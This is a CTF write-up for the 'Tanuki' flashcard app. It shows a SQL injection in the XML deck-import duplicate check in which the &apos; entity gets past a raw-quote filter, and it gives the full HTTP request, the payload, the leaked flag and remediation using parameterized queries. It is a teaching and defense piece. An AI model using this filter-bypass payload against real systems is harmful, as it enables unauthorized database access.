# Tanuki - CTF Write-up

## Challenge Summary

Tanuki is a spaced repetition flashcard application.

The application lets users register, log in, study built-in decks, create their own decks, and import or export decks as XML files.

The important feature was the XML import function. At first it looked like a normal convenience feature for moving flashcard decks around, but it also performed a backend duplicate check against the official deck library.

That duplicate check became the vulnerable path.

## Initial Recon

I started with a normal low-privileged account:

```text
tester:tester
```

After logging in, the dashboard showed several built-in flashcard decks, including astronomy, Linux trivia, and cheese-related decks.

![dashboard](images/dashboard.png)

The application also had a "My Decks" page where users could create decks manually or import one from XML.

![my decks](images/my_decks.png)

The sample XML format looked like this:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<deck>
  <name>My Imported Deck</name>
  <description>A deck I built elsewhere</description>
  <category>General</category>
  <cards>
    <card>
      <front>Front of card</front>
      <back>Back of card</back>
    </card>
  </cards>
</deck>
```

In Burp, importing a deck sent the XML body to:

```http
POST /api/decks/import
Host: <challenge-host>
Authorization: Bearer <redacted>
Content-Type: application/xml
```

![import request](images/import_request.png)

## Finding the Interesting Behavior

I first imported a normal XML deck to understand the expected response.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<deck>
  <name>test deck</name>
  <description>normal import test</description>
  <category>Probe</category>
  <cards>
    <card>
      <front>x</front>
      <back>y</back>
    </card>
  </cards>
</deck>
```

The server accepted it:

```json
{
  "imported": true,
  "message": "Deck imported successfully",
  "cards_count": 1
}
```

Then I tried importing a deck with the same name as one of the official decks:

```xml
<name>Planets &amp; Moons</name>
```

The response changed:

```json
{
  "imported": false,
  "message": "A deck with this name is already in the official library",
  "matches": [
    {
      "name": "Planets & Moons",
      "description": "Learn about the planets in our solar system and their natural satellites"
    }
  ]
}
```

![duplicate response](images/duplicate_response.png)

This was the first useful clue.

The importer was not only parsing XML. It was also taking the imported deck name and querying the backend database to check whether the deck already existed in the official library.

## First SQL Injection Attempt

Since the duplicate check depended on the imported deck name, I tested a basic SQL injection payload:

```xml
<name>x' OR 1=1 --</name>
```

The server rejected it:

```json
{
  "error": "Deck name contains an unsupported character"
}
```

So the application was filtering raw single quotes in the deck name.

At this point, the endpoint still looked suspicious because the input was XML. XML parsers decode entities before the application uses the parsed value.

That means this XML:

```xml
&apos;
```

becomes this character after parsing:

```text
'
```

If the application validates the raw XML string but uses the decoded XML value in SQL, `&apos;` can bypass a simple quote filter.

## Bypassing the Filter with XML Entities

I changed the payload so the single quote was represented as the XML entity `&apos;`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<deck>
  <name>x&apos; OR 1=1 --</name>
  <description>probe</description>
  <category>Probe</category>
  <cards>
    <card>
      <front>x</front>
      <back>y</back>
    </card>
  </cards>
</deck>
```

The HTTP request looked like this:

```http
POST /api/decks/import HTTP/2
Host: <challenge-host>
Authorization: Bearer <redacted>
Content-Type: application/xml
Accept: application/json

<?xml version="1.0" encoding="UTF-8"?>
<deck>
  <name>x&apos; OR 1=1 --</name>
  <description>probe</description>
  <category>Probe</category>
  <cards>
    <card>
      <front>x</front>
      <back>y</back>
    </card>
  </cards>
</deck>
```

![sqli request](images/sqli_request.png)

This time the request was accepted and the duplicate-check response returned every official deck.

The key part of the response was:

```json
{
  "imported": false,
  "message": "A deck with this name is already in the official library",
  "matches": [
    {
      "name": "Planets & Moons",
      "description": "Learn about the planets in our solar system and their natural satellites"
    },
    {
      "name": "Linux Trivia",
      "description": "Essential Linux commands, history, and system knowledge"
    },
    {
      "name": "Cheese Origins",
      "description": "Discover famous cheeses from around the world and their origins"
    },
    {
      "name": "JLPT N1 Certification Answer Key",
      "description": "bug{XvjLPnkhRXDHgP16cbWKBkEEVYOreqMo}"
    }
  ]
}
```

![flag response](images/flag_response.png)

The hidden deck was not visible in the normal dashboard, but the SQL injection forced the duplicate check to return it.

The flag was stored in the hidden deck description.

## Flag

```text
bug{XvjLPnkhRXDHgP16cbWKBkEEVYOreqMo}
```

## Root Cause

The vulnerability was caused by unsafe SQL construction in the XML import duplicate-check logic.

The backend likely performed logic similar to:

```js
const name = parsedXml.deck.name;

db.query(`
  SELECT name, description
  FROM decks
  WHERE official = 1
  AND name = '${name}'
`);
```

The application tried to block a raw single quote in the deck name, but XML entity decoding happened before the value was used by the backend.

So this input:

```xml
<name>x&apos; OR 1=1 --</name>
```

became this SQL value:

```text
x' OR 1=1 --
```

That changed the query condition into something equivalent to:

```sql
WHERE official = 1
AND name = 'x' OR 1=1 --'
```

Because `OR 1=1` is always true, the duplicate check returned all official decks, including the hidden answer-key deck containing the flag.

## Impact

The vulnerability allowed an authenticated user to inject SQL through the XML deck import feature.

In this challenge, the exposed impact was information disclosure. The attacker could force the application to return hidden official deck records that were not shown in the normal UI.

The leaked record was:

```text
JLPT N1 Certification Answer Key
```

and its description contained the flag.

In a real application, this kind of bug could expose private decks, user data, password reset tokens, email addresses, or other sensitive database records depending on how the query is written.

## Remediation

The backend should not build SQL queries by concatenating XML-derived values.

Recommended fixes:

* Use parameterized queries for all database access
* Validate data after XML parsing, not only before or during parsing
* Treat XML entities as decoded user input
* Reject unexpected XML features if they are not needed
* Keep the duplicate-check query scoped to the intended table and fields
* Avoid returning internal matching records directly to the user
* Add tests for encoded SQL metacharacters such as `&apos;`

A safer query pattern would be:

```js
db.query(
  "SELECT name, description FROM decks WHERE official = ? AND name = ?",
  [1, name]
);
```

With parameterized queries, the decoded quote remains data and cannot change the SQL structure.

## Conclusion

Tanuki's XML import feature performed a duplicate-name check against official decks.

A direct SQL injection attempt using a raw single quote was blocked, but the application accepted XML entity encoding. By replacing the quote with `&apos;`, the payload survived validation and was decoded before reaching the SQL query.

The final payload was:

```xml
<name>x&apos; OR 1=1 --</name>
```

That made the backend return all official decks, including a hidden answer-key deck.

The hidden deck description contained the flag:

```text
bug{XvjLPnkhRXDHgP16cbWKBkEEVYOreqMo}
```
